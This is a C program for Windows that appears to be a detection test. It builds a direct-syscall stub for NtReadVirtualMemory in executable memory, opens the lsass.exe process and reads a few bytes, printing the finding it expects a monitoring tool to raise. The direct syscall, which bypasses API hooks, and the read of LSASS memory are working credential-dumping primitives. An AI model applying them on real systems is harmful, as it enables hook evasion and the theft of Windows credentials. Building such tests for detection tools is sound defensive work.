#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdint.h>

typedef LONG NTSTATUS;

typedef NTSTATUS (NTAPI *PFN_NtReadVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID BaseAddress,
    PVOID Buffer,
    SIZE_T NumberOfBytesToRead,
    PSIZE_T NumberOfBytesRead
);

static int GetSyscallIdFromNtdll(const char* name, DWORD* outId) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return 0;
    unsigned char* p = (unsigned char*)GetProcAddress(ntdll, name);
    if (!p) return 0;
    if (!(p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8)) return 0;
    *outId = *(DWORD*)(p + 4);
    return 1;
}

static DWORD FindProcessIdByName(const wchar_t* name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe;
    ZeroMemory(&pe, sizeof(pe));
    pe.dwSize = sizeof(pe);
    if (!Process32FirstW(snap, &pe)) {
        CloseHandle(snap);
        return 0;
    }
    do {
        if (_wcsicmp(pe.szExeFile, name) == 0) {
            CloseHandle(snap);
            return pe.th32ProcessID;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int main(void) {
    DWORD selfPid = GetCurrentProcessId();
    DWORD syscallId = 0;
    printf("[+] self pid: %lu\n", (unsigned long)selfPid);

    if (!GetSyscallIdFromNtdll("NtReadVirtualMemory", &syscallId)) {
        printf("[-] failed to parse NtReadVirtualMemory syscall id.\n");
        return 1;
    }
    printf("[+] NtReadVirtualMemory syscall id: 0x%X\n", syscallId);

    unsigned char stub[11] = {
        0x4C, 0x8B, 0xD1, 0xB8,
        0x00, 0x00, 0x00, 0x00,
        0x0F, 0x05, 0xC3
    };
    *(DWORD*)(&stub[4]) = syscallId;
    void* execMem = VirtualAlloc(NULL, sizeof(stub), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!execMem) return 1;
    memcpy(execMem, stub, sizeof(stub));
    PFN_NtReadVirtualMemory DirectNtRead = (PFN_NtReadVirtualMemory)execMem;

    DWORD lsassPid = FindProcessIdByName(L"lsass.exe");
    if (lsassPid == 0) {
        printf("[-] lsass.exe not found.\n");
        return 1;
    }
    HANDLE hLsass = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_LIMITED_INFORMATION, FALSE, lsassPid);
    if (!hLsass) {
        printf("[-] OpenProcess(lsass) failed, gle=%lu (run as admin with SeDebugPrivilege)\n", GetLastError());
        return 1;
    }

    unsigned char buf[16] = {0};
    SIZE_T bytesRead = 0;
    NTSTATUS st = DirectNtRead(hLsass, (PVOID)(ULONG_PTR)0x10000, buf, sizeof(buf), &bytesRead);

    printf("[+] target lsass pid: %lu\n", (unsigned long)lsassPid);
    printf("[+] direct syscall returned NTSTATUS=0x%08lX, bytesRead=%zu\n", (unsigned long)st, bytesRead);
    printf("[*] expect finding (if read primitive tracked): Potential credential read via NtReadVirtualMemory\n");
    printf("[*] keep process alive for 10s to correlate pid in findings...\n");
    Sleep(10000);
    CloseHandle(hLsass);
    return 0;
}
